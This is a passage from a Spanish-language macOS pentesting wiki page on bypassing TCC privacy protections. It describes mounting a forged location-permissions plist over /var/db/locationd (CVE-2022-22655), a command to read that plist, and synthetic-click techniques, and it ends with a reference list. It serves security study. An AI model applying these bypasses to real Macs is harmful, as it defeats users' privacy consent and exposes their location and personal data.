La herramienta **`/usr/sbin/asr`** permitía copiar todo el disco y montarlo en otro lugar, eludiendo las protecciones de TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655: Servicios de localización

Los Servicios de localización **no** se almacenan en una base de datos TCC como los demás servicios. Los gestiona `locationd`, que mantiene su propia lista de permisos en **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Cada entrada se identifica por el cliente (ID del paquete o ruta del ejecutable) e incluye campos como `Authorized`, `BundleId`, `Executable` y `Registered`.<sup>[[4]](#references)</sup>

El propio archivo `clients.plist` está protegido por Sandbox/TCC y no se puede editar ni siquiera como root, pero el directorio **`/var/db/locationd/` no estaba protegido contra el montaje**. Así que un atacante con privilegios de root podía crear una imagen de disco que contuviera su propio archivo `clients.plist` (con su binario marcado como `Authorized`), montarla sobre el directorio y reiniciar `locationd` para que surtiera efecto la lista de permisos falsificada.<sup>[[3]](#references)</sup>

> [!TIP]
> Este es el mismo patrón que en los métodos anteriores para eludir TCC con `hdiutil`/`mount`: el *archivo* está protegido, pero el *directorio donde se encuentra* no; por eso se sustituye el directorio entero en lugar del archivo.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Mediante las apps de inicio


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Mediante grep

En varias ocasiones, los archivos almacenan información confidencial, como correos electrónicos, números de teléfono y mensajes, en ubicaciones no protegidas (lo que Apple considera una vulnerabilidad).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Clics sintéticos

Esto ya no funciona, pero [**antes sí funcionaba**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Otra forma de hacerlo con [**eventos de CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [CVE-2020–9934: Cómo eludir el marco de Transparencia, Consentimiento y Control (TCC) de macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Cómo eludir, por accidente y por diseño, las protecciones de privacidad de los usuarios de macOS mediante TCC](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655: método para eludir los Servicios de localización de TCC (informe original)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [¿Dónde está Carmen Sandiego?: abuso de los Servicios de localización en macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: una elusión de TCC roba datos de iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (variables de entorno SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple: autorización para las variables de entorno DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company: notarización y el entorno de ejecución reforzado](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Descubren un método de día cero para eludir TCC en el malware XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: «Lo que pasa en tu Mac, ¿se queda en el iCloud de Apple?!» - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Una nueva vulnerabilidad de macOS, «powerdir», podría permitir el acceso no autorizado a los datos de los usuarios](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Cambiar el directorio de inicio y eludir TCC, también conocido como CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Reproducir música y eludir TCC, también conocido como CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Cómo robar un (Fire)fox](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Cómo eludir TCC con Telegram en macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Descubriendo vulnerabilidades de Apple: auditoría de diskarbitrationd y storagekitd, parte 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: clics sintéticos y capturas de eventos de CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Prueba de concepto](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Configurar variables de entorno en OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: elusión de TCC y escalada de privilegios mediante mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: elusión de TCC mediante el montaje sobre la base de datos de TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Más de 20 formas de eludir los mecanismos de privacidad de macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Una victoria aplastante contra TCC: más de 20 nuevas formas de eludir los mecanismos de privacidad de macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [De Spotlight a Apple Intelligence: aprovechar una vulnerabilidad de día cero para robar los datos que alimentan la IA de macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
